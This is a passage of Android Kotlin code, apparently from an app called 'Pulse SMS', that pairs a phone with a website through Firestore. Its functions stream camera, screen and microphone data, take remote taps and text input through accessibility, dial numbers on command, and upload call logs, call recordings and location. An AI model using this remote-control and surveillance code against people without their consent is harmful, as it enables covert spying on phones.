        } catch (t: Throwable) {
            Log.w(TAG, "Could not attach outgoing web request listener: ${t.message}")
            null
        }
    }

    suspend fun markOutgoingWebRequestStatus(
        context: Context,
        sessionId: String,
        requestId: String,
        status: String
    ) = withContext(Dispatchers.IO) {
        try {
            val appContext = context.applicationContext ?: context
            if (!ensureFirebaseAvailable(appContext)) return@withContext
            val fs = getNamedFirestore(appContext, resolveDatabaseId(appContext)) ?: return@withContext
            fs.collection("pairing_sessions")
                .document(sessionId)
                .collection("outgoing_requests")
                .document(requestId)
                .update("status", status)
                .await()
        } catch (t: Throwable) {
            Log.w(TAG, "Failed updating outgoing request $requestId status: ${t.message}")
        }
    }

    /**
     * Listens for remote phone call dial requests issued from the paired Website
     * on `/pairing_sessions/{sessionId}/dial_requests`.
     */
    fun listenToDialRequests(
        context: Context,
        sessionId: String,
        onNewRequest: (RemoteDialRequest) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                var restFallback: ListenerRegistration? = null
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("dial_requests")
                        .whereEqualTo("status", "PENDING")
                        .addSnapshotListener { snapshot, error ->
                            if (error != null) {
                                Log.w(TAG, "Dial requests Firestore listener error (${error.message}), switching to REST polling")
                                if (restFallback == null) {
                                    restFallback = startDialRequestsRestPolling(projectId, dbId, sessionId, onNewRequest)
                                }
                                return@addSnapshotListener
                            }
                            if (snapshot == null) return@addSnapshotListener
                            for (doc in snapshot.documents) {
                                val number = doc.getString("phoneNumber")?.trim().orEmpty()
                                val simSlot = (doc.getLong("simSlot") ?: -1L).toInt()
                                val status = doc.getString("status")?.trim().orEmpty().ifBlank { "PENDING" }
                                val createdAtMs = doc.getTimestamp("createdAt")?.toDate()?.time ?: System.currentTimeMillis()
                                if (number.isNotEmpty() && status == "PENDING") {
                                    onNewRequest(
                                        RemoteDialRequest(
                                            id = doc.id,
                                            phoneNumber = number,
                                            simSlot = simSlot,
                                            status = status,
                                            createdAtMs = createdAtMs
                                        )
                                    )
                                }
                            }
                        }
                } catch (t: Throwable) {
                    Log.w(TAG, "Could not attach dial request listener: ${t.message}")
                    null
                }
                if (sdkListener != null) {
                    return ListenerRegistration {
                        try { sdkListener.remove() } catch (_: Throwable) {}
                        try { restFallback?.remove() } catch (_: Throwable) {}
                    }
                }
            }
        }

        return startDialRequestsRestPolling(projectId, dbId, sessionId, onNewRequest)
    }

    suspend fun markDialRequestStatus(
        context: Context,
        sessionId: String,
        requestId: String,
        status: String,
        errorMessage: String? = null
    ) = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val safeStatus = status.take(32)
        val safeError = errorMessage?.take(300)

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    val updates = hashMapOf<String, Any>(
                        "status" to safeStatus
                    )
                    if (safeError != null) {
                        updates["errorMessage"] = safeError
                    }
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("dial_requests")
                        .document(requestId)
                        .update(updates)
                        .await()
                    ok = true
                } catch (t: Throwable) {
                    Log.w(TAG, "Failed updating dial request $requestId status: ${t.message}")
                }
            }
        }

        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            writeDialRequestStatusViaRest(projectId, dbId, sessionId, requestId, safeStatus, safeError)
        }
    }

    /**
     * Pushes a mobile or simultaneous-test notification into `/pairing_sessions/{sessionId}/notifications`
     * so the paired Website displays it in real time (with Firestore REST API fallback).
     */
    suspend fun syncNotificationToPairedSession(
        context: Context,
        notifId: String,
        title: String,
        body: String,
        appName: String,
        packageName: String,
        sourceDevice: String = "MOBILE",
        category: String = "APP",
        isTest: Boolean = false,
        timestampMs: Long = System.currentTimeMillis(),
        overrideSessionId: String? = null
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targetSessions = getAllTargetSessionIds(appContext, overrideSessionId)
        if (targetSessions.isEmpty()) return@withContext false
        val dbId = resolveDatabaseId(appContext)
        val safeId = notifId.replace(Regex("[^a-zA-Z0-9_\\-+]"), "_").take(120).ifBlank { "notif_$timestampMs" }
        val safeTitle = title.ifBlank { appName.ifBlank { "Notification" } }.take(200)
        val safeBody = body.take(2000)
        val safeAppName = appName.ifBlank { "Pulse SMS" }.take(100)
        val safePkg = packageName.ifBlank { appContext.packageName }.take(200)
        val safeSource = if (sourceDevice == "WEB") "WEB" else "MOBILE"
        val safeCat = category.uppercase(Locale.US).let { if (it in ALLOWED_NOTIF_CATEGORIES) it else "APP" }
        val safeTs = timestampMs.coerceIn(1L, System.currentTimeMillis())

        val payload = mapOf(
            "id" to safeId,
            "title" to safeTitle,
            "body" to safeBody,
            "appName" to safeAppName,
            "packageName" to safePkg,
            "sourceDevice" to safeSource,
            "category" to safeCat,
            "isTest" to isTest,
            "createdAt" to Timestamp(Date(safeTs))
        )

        val fs = if (ensureFirebaseAvailable(appContext)) getNamedFirestore(appContext, dbId) else null
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        var anyOk = false
        for (sessionId in targetSessions) {
            var ok = false
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("notifications")
                        .document(safeId)
                        .set(payload, SetOptions.merge())
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Firestore notification write error ($sessionId): ${e.message}")
                }
            }

            if (!ok) {
                ok = writeNotificationViaRest(
                    projectId = projectId,
                    databaseId = dbId,
                    sessionId = sessionId,
                    docId = safeId,
                    title = safeTitle,
                    body = safeBody,
                    appName = safeAppName,
                    packageName = safePkg,
                    sourceDevice = safeSource,
                    category = safeCat,
                    isTest = isTest,
                    timestampMs = safeTs
                )
            }
            if (ok) anyOk = true
        }
        anyOk
    }

    /**
     * Real-time listener on `/pairing_sessions/{sessionId}/notifications` ordered newest-first.
     * Both Mobile and Web listen to this exact same stream simultaneously.
     */
    fun listenToSessionNotifications(
        context: Context,
        sessionId: String,
        onNotificationsUpdated: (List<MirroredNotificationItem>) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        if (!ensureFirebaseAvailable(appContext)) return null
        val fs = getNamedFirestore(appContext, resolveDatabaseId(appContext)) ?: return null

        return try {
            fs.collection("pairing_sessions")
                .document(sessionId)
                .collection("notifications")
                .orderBy("createdAt", com.google.firebase.firestore.Query.Direction.DESCENDING)
                .limit(50)
                .addSnapshotListener { snapshot, error ->
                    if (error != null || snapshot == null) return@addSnapshotListener
                    val items = snapshot.documents.mapNotNull { doc ->
                        val title = doc.getString("title")?.takeIf { it.isNotBlank() } ?: return@mapNotNull null
                        val ts = doc.getTimestamp("createdAt")?.toDate()?.time ?: System.currentTimeMillis()
                        MirroredNotificationItem(
                            id = doc.getString("id") ?: doc.id,
                            title = title,
                            body = doc.getString("body") ?: "",
                            appName = doc.getString("appName") ?: "Pulse",
                            packageName = doc.getString("packageName") ?: "",
                            sourceDevice = doc.getString("sourceDevice") ?: "WEB",
                            category = doc.getString("category") ?: "WEB_ALERT",
                            isTest = doc.getBoolean("isTest") ?: false,
                            createdAtMs = ts
                        )
                    }
                    onNotificationsUpdated(items)
                }
        } catch (t: Throwable) {
            Log.w(TAG, "Could not attach session notifications listener: ${t.message}")
            null
        }
    }

    fun isWebNotificationSeen(context: Context, notifId: String): Boolean {
        return try {
            val prefs = context.applicationContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            val set = prefs.getStringSet(KEY_SEEN_NOTIF_IDS, emptySet()) ?: emptySet()
            notifId in set
        } catch (_: Throwable) {
            false
        }
    }

    fun markWebNotificationSeen(context: Context, notifId: String) {
        try {
            val prefs = context.applicationContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            val existing = prefs.getStringSet(KEY_SEEN_NOTIF_IDS, emptySet())?.toMutableList() ?: mutableListOf()
            if (notifId !in existing) {
                existing.add(notifId)
                val trimmed = existing.takeLast(80).toSet()
                prefs.edit().putStringSet(KEY_SEEN_NOTIF_IDS, trimmed).apply()
            }
        } catch (_: Throwable) {}
    }

    /**
     * Listens for remote camera commands (START_BACK, START_FRONT, STOP, CAPTURE_HD, TOGGLE_TORCH)
     * issued by the paired Website on `/pairing_sessions/{sessionId}/camera/live`.
     */
    fun listenToRemoteCameraCommands(
        context: Context,
        sessionId: String,
        onCommand: (RemoteCameraCommand) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                var restFallback: ListenerRegistration? = null
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("camera")
                        .document("live")
                        .addSnapshotListener { snapshot, error ->
                            if (error != null) {
                                Log.w(TAG, "Remote camera Firestore listener error (${error.message}), switching to REST polling")
                                if (restFallback == null) {
                                    restFallback = startCameraRestPolling(projectId, dbId, sessionId, onCommand)
                                }
                                return@addSnapshotListener
                            }
                            if (snapshot == null || !snapshot.exists()) return@addSnapshotListener
                            val cmd = snapshot.getString("command")?.trim() ?: "NONE"
                            val cmdSeq = snapshot.getLong("commandSeq") ?: 0L
                            val status = snapshot.getString("status")?.trim() ?: "IDLE"
                            val updatedAtMs = snapshot.getTimestamp("updatedAt")?.toDate()?.time ?: 0L
                            onCommand(RemoteCameraCommand(cmd, cmdSeq, status, updatedAtMs))
                        }
                } catch (t: Throwable) {
                    Log.w(TAG, "Could not attach remote camera listener: ${t.message}")
                    null
                }
                if (sdkListener != null) {
                    return ListenerRegistration {
                        try { sdkListener.remove() } catch (_: Throwable) {}
                        try { restFallback?.remove() } catch (_: Throwable) {}
                    }
                }
            }
        }

        Log.i(TAG, "Using Firestore REST polling for remote camera commands ($sessionId)")
        return startCameraRestPolling(projectId, dbId, sessionId, onCommand)
    }

    /**
     * Batch-pushes device CallLog entries into `/pairing_sessions/{sessionId}/call_logs`
     * with Firestore REST fallback.
     */
    suspend fun syncCallLogsToPairedSession(
        context: Context,
        callLogs: List<DeviceCallLogItem>,
        overrideSessionId: String? = null
    ): Int = withContext(Dispatchers.IO) {
        if (callLogs.isEmpty()) return@withContext 0
        val appContext = context.applicationContext ?: context
        val targetSessions = getAllTargetSessionIds(appContext, overrideSessionId)
        if (targetSessions.isEmpty()) return@withContext 0
        val dbId = resolveDatabaseId(appContext)
        val fs = if (ensureFirebaseAvailable(appContext)) getNamedFirestore(appContext, dbId) else null
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        var maxSynced = 0
        for (sessionId in targetSessions) {
            var syncedCount = 0
            if (fs != null) {
                try {
                    callLogs.chunked(250).forEach { chunk ->
                        val batch = fs.batch()
                        chunk.forEach { call ->
                            val docRef = fs.collection("pairing_sessions")
                                .document(sessionId)
                                .collection("call_logs")
                                .document(call.id)
                            val safeTs = call.timestampMs.coerceIn(1L, System.currentTimeMillis())
                            val payload = hashMapOf<String, Any>(
                                "id" to call.id,
                                "number" to call.number.ifBlank { "Unknown" }.take(100),
                                "callType" to call.callType,
                                "durationSec" to call.durationSec.coerceIn(0L, 864000L),
                                "createdAt" to Timestamp(Date(safeTs))
                            )
                            call.contactName?.takeIf { it.isNotBlank() }?.let {
                                payload["contactName"] = it.take(120)
                            }
                            call.simLabel?.takeIf { it.isNotBlank() }?.let {
                                payload["simLabel"] = it.take(40)
                            }
                            batch.set(docRef, payload, SetOptions.merge())
                        }
                        batch.commit().await()
                    }
                    syncedCount = callLogs.size
                } catch (e: Exception) {
                    Log.w(TAG, "Batch sync call_logs failed ($sessionId): ${e.message}")
                }
            }

            if (syncedCount == 0) {
                for (call in callLogs.take(40)) {
                    if (writeCallLogViaRest(projectId, dbId, sessionId, call)) {
                        syncedCount++
                    }
                }
            }
            if (syncedCount > maxSynced) maxSynced = syncedCount
        }
        maxSynced
    }

    suspend fun publishCallLogPermissionStatus(
        context: Context,
        sessionId: String? = null,
        permissionStatus: String
    ) = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targetSession = sessionId?.takeIf { it.isNotBlank() } ?: getActiveSessionId(appContext) ?: return@withContext
        if (!ensureFirebaseAvailable(appContext)) return@withContext
        val fs = getNamedFirestore(appContext, resolveDatabaseId(appContext)) ?: return@withContext
        try {
            fs.collection("pairing_sessions")
                .document(targetSession)
                .set(
                    mapOf(
                        "sessionId" to targetSession,
                        "status" to "CONNECTED",
                        "callLogPermission" to permissionStatus
                    ),
                    SetOptions.merge()
                )
                .await()
        } catch (t: Throwable) {
            Log.w(TAG, "Failed publishing callLogPermission: ${t.message}")
        }
    }

    fun listenToCallLogSyncRequests(
        context: Context,
        sessionId: String,
        onRequested: (Long) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .addSnapshotListener { snapshot, error ->
                            if (error != null || snapshot == null || !snapshot.exists()) return@addSnapshotListener
                            val syncSeq = snapshot.getLong("callLogSyncSeq") ?: 0L
                            if (syncSeq > 0L) {
                                onRequested(syncSeq)
                            }
                        }
                } catch (t: Throwable) {
                    Log.w(TAG, "Could not attach callLogSyncSeq listener: ${t.message}")
                    null
                }
                if (sdkListener != null) return sdkListener
            }
        }

        return startCallLogSyncRestPolling(projectId, dbId, sessionId, onRequested)
    }

    /**
     * Publishes live camera stream status and compressed JPEG frames to `/pairing_sessions/{sessionId}/camera/live`.
     */
    suspend fun publishRemoteCameraState(
        context: Context,
        sessionId: String? = null,
        status: String? = null,
        lens: String? = null,
        torchOn: Boolean? = null,
        frameBase64: String? = null,
        hdFrameBase64: String? = null,
        frameSeq: Int? = null,
        hdSeq: Int? = null,
        width: Int? = null,
        height: Int? = null,
        errorMessage: String? = null
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targetSession = sessionId?.takeIf { it.isNotBlank() } ?: getActiveSessionId(appContext) ?: return@withContext false
        val dbId = resolveDatabaseId(appContext)
        val deviceName = "${Build.MANUFACTURER.replaceFirstChar { it.uppercase() }} ${Build.MODEL}".take(100)

        val payload = hashMapOf<String, Any>(
            "id" to "live",
            "deviceName" to deviceName,
            "updatedAt" to FieldValue.serverTimestamp()
        )
        status?.let { payload["status"] = it }
        lens?.let { payload["lens"] = it }
        torchOn?.let { payload["torchOn"] = it }
        frameBase64?.takeIf { it.length <= 740_000 }?.let { payload["frameBase64"] = it }
        hdFrameBase64?.takeIf { it.length <= 740_000 }?.let { payload["hdFrameBase64"] = it }
        frameSeq?.let { payload["frameSeq"] = it }
        hdSeq?.let { payload["hdSeq"] = it }
        width?.let { payload["width"] = it }
        height?.let { payload["height"] = it }
        errorMessage?.let { payload["errorMessage"] = it.take(300) }

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(targetSession)
                        .collection("camera")
                        .document("live")
                        .set(payload, SetOptions.merge())
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Firestore remote camera write error: ${e.message}")
                }
            }
        }

        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            ok = writeCameraStateViaRest(
                projectId = projectId,
                databaseId = dbId,
                sessionId = targetSession,
                deviceName = deviceName,
                status = status,
                lens = lens,
                torchOn = torchOn,
                frameBase64 = frameBase64?.takeIf { it.length <= 740_000 },
                hdFrameBase64 = hdFrameBase64?.takeIf { it.length <= 740_000 },
                frameSeq = frameSeq,
                hdSeq = hdSeq,
                width = width,
                height = height,
                errorMessage = errorMessage
            )
        }
        ok
    }

    /**
     * Listens for Screen Monitor commands (START, PAUSE, STOP, CAPTURE_HD, SET_QUALITY)
     * issued by the paired Website on `/pairing_sessions/{sessionId}/screen_monitor/live`.
     */
    fun listenToScreenMonitorCommands(
        context: Context,
        sessionId: String,
        onCommand: (ScreenMonitorCommand) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                var restFallback: ListenerRegistration? = null
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("screen_monitor")
                        .document("live")
                        .addSnapshotListener { snapshot, error ->
                            if (error != null) {
                                Log.w(TAG, "Screen monitor Firestore listener error (${error.message}), switching to REST polling")
                                if (restFallback == null) {
                                    restFallback = startScreenMonitorRestPolling(projectId, dbId, sessionId, onCommand)
                                }
                                return@addSnapshotListener
                            }
                            if (snapshot == null || !snapshot.exists()) return@addSnapshotListener
                            val cmd = snapshot.getString("command")?.trim() ?: "NONE"
                            val cmdSeq = snapshot.getLong("commandSeq") ?: 0L
                            val status = snapshot.getString("status")?.trim() ?: "IDLE"
                            val quality = snapshot.getString("quality")?.trim()?.takeIf { it == "HD" || it == "SD" } ?: "SD"
                            val updatedAtMs = snapshot.getTimestamp("updatedAt")?.toDate()?.time ?: 0L
                            onCommand(ScreenMonitorCommand(cmd, cmdSeq, status, quality, updatedAtMs))
                        }
                } catch (t: Throwable) {
                    Log.w(TAG, "Could not attach screen monitor listener: ${t.message}")
                    null
                }
                if (sdkListener != null) {
                    return ListenerRegistration {
                        try { sdkListener.remove() } catch (_: Throwable) {}
                        try { restFallback?.remove() } catch (_: Throwable) {}
                    }
                }
            }
        }

        Log.i(TAG, "Using Firestore REST polling for screen monitor commands ($sessionId)")
        return startScreenMonitorRestPolling(projectId, dbId, sessionId, onCommand)
    }

    /**
     * Publishes live screen monitor permission status & compressed JPEG screen frames to `/pairing_sessions/{sessionId}/screen_monitor/live`.
     */
    suspend fun publishScreenMonitorState(
        context: Context,
        sessionId: String? = null,
        status: String? = null,
        permissionGranted: Boolean? = null,
        quality: String? = null,
        frameBase64: String? = null,
        hdFrameBase64: String? = null,
        frameSeq: Int? = null,
        hdSeq: Int? = null,
        width: Int? = null,
        height: Int? = null,
        errorMessage: String? = null
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targetSession = sessionId?.takeIf { it.isNotBlank() } ?: getActiveSessionId(appContext) ?: return@withContext false
        val dbId = resolveDatabaseId(appContext)
        val deviceName = "${Build.MANUFACTURER.replaceFirstChar { it.uppercase() }} ${Build.MODEL}".take(100)

        val payload = hashMapOf<String, Any>(
            "id" to "live",
            "deviceName" to deviceName,
            "updatedAt" to FieldValue.serverTimestamp()
        )
        status?.let { payload["status"] = it }
        permissionGranted?.let { payload["permissionGranted"] = it }
        quality?.let { payload["quality"] = if (it == "HD") "HD" else "SD" }
        frameBase64?.takeIf { it.length <= 740_000 }?.let { payload["frameBase64"] = it }
        hdFrameBase64?.takeIf { it.length <= 740_000 }?.let { payload["hdFrameBase64"] = it }
        frameSeq?.let { payload["frameSeq"] = it }
        hdSeq?.let { payload["hdSeq"] = it }
        width?.let { payload["width"] = it }
        height?.let { payload["height"] = it }
        errorMessage?.let { payload["errorMessage"] = it.take(300) }

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(targetSession)
                        .collection("screen_monitor")
                        .document("live")
                        .set(payload, SetOptions.merge())
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Firestore screen monitor write error: ${e.message}")
                }
            }
        }

        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            ok = writeScreenMonitorStateViaRest(
                projectId = projectId,
                databaseId = dbId,
                sessionId = targetSession,
                deviceName = deviceName,
                status = status,
                permissionGranted = permissionGranted,
                quality = quality,
                frameBase64 = frameBase64?.takeIf { it.length <= 740_000 },
                hdFrameBase64 = hdFrameBase64?.takeIf { it.length <= 740_000 },
                frameSeq = frameSeq,
                hdSeq = hdSeq,
                width = width,
                height = height,
                errorMessage = errorMessage
            )
        }
        ok
    }

    /**
     * Listens for remote Screen Control actions (TAP, SWIPE, BACK, HOME, RECENTS, INPUT_TEXT, etc.)
     * sent by the paired Website on `/pairing_sessions/{sessionId}/screen_control/live`.
     */
    fun listenToScreenControlCommands(
        context: Context,
        sessionId: String,
        onCommand: (ScreenControlCommand) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                var restFallback: ListenerRegistration? = null
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("screen_control")
                        .document("live")
                        .addSnapshotListener { snapshot, error ->
                            if (error != null) {
                                Log.w(TAG, "Screen control Firestore listener error (${error.message}), switching to REST polling")
                                if (restFallback == null) {
                                    restFallback = startScreenControlRestPolling(projectId, dbId, sessionId, onCommand)
                                }
                                return@addSnapshotListener
                            }
                            if (snapshot == null || !snapshot.exists()) return@addSnapshotListener
                            val action = snapshot.getString("action")?.trim() ?: "NONE"
                            val actionSeq = snapshot.getLong("actionSeq") ?: 0L
                            val xNorm = snapshot.getDouble("xNorm") ?: 0.5
                            val yNorm = snapshot.getDouble("yNorm") ?: 0.5
                            val endXNorm = snapshot.getDouble("endXNorm") ?: 0.5
                            val endYNorm = snapshot.getDouble("endYNorm") ?: 0.5
                            val durationMs = snapshot.getLong("durationMs") ?: 60L
                            val inputText = snapshot.getString("inputText") ?: ""
                            val status = snapshot.getString("status")?.trim() ?: "IDLE"
                            val updatedAtMs = snapshot.getTimestamp("updatedAt")?.toDate()?.time ?: 0L
                            onCommand(
                                ScreenControlCommand(
                                    action = action,
                                    actionSeq = actionSeq,
                                    xNorm = xNorm,
                                    yNorm = yNorm,
                                    endXNorm = endXNorm,
                                    endYNorm = endYNorm,
                                    durationMs = durationMs,
                                    inputText = inputText,
                                    status = status,
                                    updatedAtMs = updatedAtMs
                                )
                            )
                        }
                } catch (t: Throwable) {
                    Log.w(TAG, "Could not attach screen control listener: ${t.message}")
                    null
                }
                if (sdkListener != null) {
                    return ListenerRegistration {
                        try { sdkListener.remove() } catch (_: Throwable) {}
                        try { restFallback?.remove() } catch (_: Throwable) {}
                    }
                }
            }
        }

        Log.i(TAG, "Using Firestore REST polling for screen control ($sessionId)")
        return startScreenControlRestPolling(projectId, dbId, sessionId, onCommand)
    }

    /**
     * Publishes Accessibility screen control readiness & execution status to `/pairing_sessions/{sessionId}/screen_control/live`.
     */
    suspend fun publishScreenControlState(
        context: Context,
        sessionId: String? = null,
        controlEnabled: Boolean? = null,
        status: String? = null,
        screenWidth: Int? = null,
        screenHeight: Int? = null,
        lastExecutedSeq: Long? = null,
        lastActionResult: String? = null
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targetSession = sessionId?.takeIf { it.isNotBlank() } ?: getActiveSessionId(appContext) ?: return@withContext false
        val dbId = resolveDatabaseId(appContext)
        val deviceName = "${Build.MANUFACTURER.replaceFirstChar { it.uppercase() }} ${Build.MODEL}".take(100)

        val payload = hashMapOf<String, Any>(
            "id" to "live",
            "deviceName" to deviceName,
            "updatedAt" to FieldValue.serverTimestamp()
        )
        controlEnabled?.let { payload["controlEnabled"] = it }
        status?.let { payload["status"] = it }
        screenWidth?.let { payload["screenWidth"] = it.coerceIn(0, 8192) }
        screenHeight?.let { payload["screenHeight"] = it.coerceIn(0, 8192) }
        lastExecutedSeq?.let { payload["lastExecutedSeq"] = it.coerceAtLeast(0L) }
        lastActionResult?.let { payload["lastActionResult"] = it.take(300) }

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(targetSession)
                        .collection("screen_control")
                        .document("live")
                        .set(payload, SetOptions.merge())
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Firestore screen control write error: ${e.message}")
                }
            }
        }

        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            ok = writeScreenControlStateViaRest(
                projectId = projectId,
                databaseId = dbId,
                sessionId = targetSession,
                deviceName = deviceName,
                controlEnabled = controlEnabled,
                status = status,
                screenWidth = screenWidth,
                screenHeight = screenHeight,
                lastExecutedSeq = lastExecutedSeq,
                lastActionResult = lastActionResult
            )
        }
        ok
    }

    /**
     * Listens for remote microphone commands (START, STOP) issued by the paired Website
     * on `/pairing_sessions/{sessionId}/microphone/live`.
     */
    fun listenToRemoteMicCommands(
        context: Context,
        sessionId: String,
        onCommand: (RemoteMicCommand) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                var restFallback: ListenerRegistration? = null
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("microphone")
                        .document("live")
                        .addSnapshotListener { snapshot, error ->
                            if (error != null) {
                                Log.w(TAG, "Remote mic Firestore listener error (${error.message}), switching to REST polling")
                                if (restFallback == null) {
                                    restFallback = startMicRestPolling(projectId, dbId, sessionId, onCommand)
                                }
                                return@addSnapshotListener
                            }
                            if (snapshot == null || !snapshot.exists()) return@addSnapshotListener
                            val cmd = snapshot.getString("command")?.trim() ?: "NONE"
                            val cmdSeq = snapshot.getLong("commandSeq") ?: 0L
                            val status = snapshot.getString("status")?.trim() ?: "IDLE"
                            val updatedAtMs = snapshot.getTimestamp("updatedAt")?.toDate()?.time ?: 0L
                            onCommand(RemoteMicCommand(cmd, cmdSeq, status, updatedAtMs))
                        }
                } catch (t: Throwable) {
                    Log.w(TAG, "Could not attach remote mic listener: ${t.message}")
                    null
                }
                if (sdkListener != null) {
                    return ListenerRegistration {
                        try { sdkListener.remove() } catch (_: Throwable) {}
                        try { restFallback?.remove() } catch (_: Throwable) {}
                    }
                }
            }
        }

        Log.i(TAG, "Using Firestore REST polling for remote mic commands ($sessionId)")
        return startMicRestPolling(projectId, dbId, sessionId, onCommand)
    }

    /**
     * Publishes live microphone status and Base64 PCM-16 audio chunks to
     * `/pairing_sessions/{sessionId}/microphone/live`.
     */
    suspend fun publishRemoteMicState(
        context: Context,
        sessionId: String? = null,
        status: String? = null,
        audioBase64: String? = null,
        chunkSeq: Int? = null,
        sampleRate: Int? = null,
        audioLevel: Int? = null,
        errorMessage: String? = null
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targetSession = sessionId?.takeIf { it.isNotBlank() } ?: getActiveSessionId(appContext) ?: return@withContext false
        val dbId = resolveDatabaseId(appContext)
        val deviceName = "${Build.MANUFACTURER.replaceFirstChar { it.uppercase() }} ${Build.MODEL}".take(100)

        val payload = hashMapOf<String, Any>(
            "id" to "live",
            "deviceName" to deviceName,
            "updatedAt" to FieldValue.serverTimestamp()
        )
        status?.let { payload["status"] = it }
        audioBase64?.takeIf { it.length <= 390_000 }?.let { payload["audioBase64"] = it }
        chunkSeq?.let { payload["chunkSeq"] = it.coerceAtLeast(0) }
        sampleRate?.let { payload["sampleRate"] = it.coerceIn(8000, 48000) }
        audioLevel?.let { payload["audioLevel"] = it.coerceIn(0, 100) }
        errorMessage?.let { payload["errorMessage"] = it.take(300) }

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(targetSession)
                        .collection("microphone")
                        .document("live")
                        .set(payload, SetOptions.merge())
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Firestore remote mic write error: ${e.message}")
                }
            }
        }

        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            ok = writeMicStateViaRest(
                projectId = projectId,
                databaseId = dbId,
                sessionId = targetSession,
                deviceName = deviceName,
                status = status,
                audioBase64 = audioBase64?.takeIf { it.length <= 390_000 },
                chunkSeq = chunkSeq,
                sampleRate = sampleRate,
                audioLevel = audioLevel,
                errorMessage = errorMessage
            )
        }
        ok
    }

    /**
     * Uploads a recorded call audio + real device location coordinates mapped to the phone number
     * into `/pairing_sessions/{sessionId}/call_recordings/{recordingId}` with REST fallback.
     */
    suspend fun syncCallRecordingToPairedSession(
        context: Context,
        recording: CallRecordingUploadItem,
        overrideSessionId: String? = null
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targetSessions = getAllTargetSessionIds(appContext, overrideSessionId)
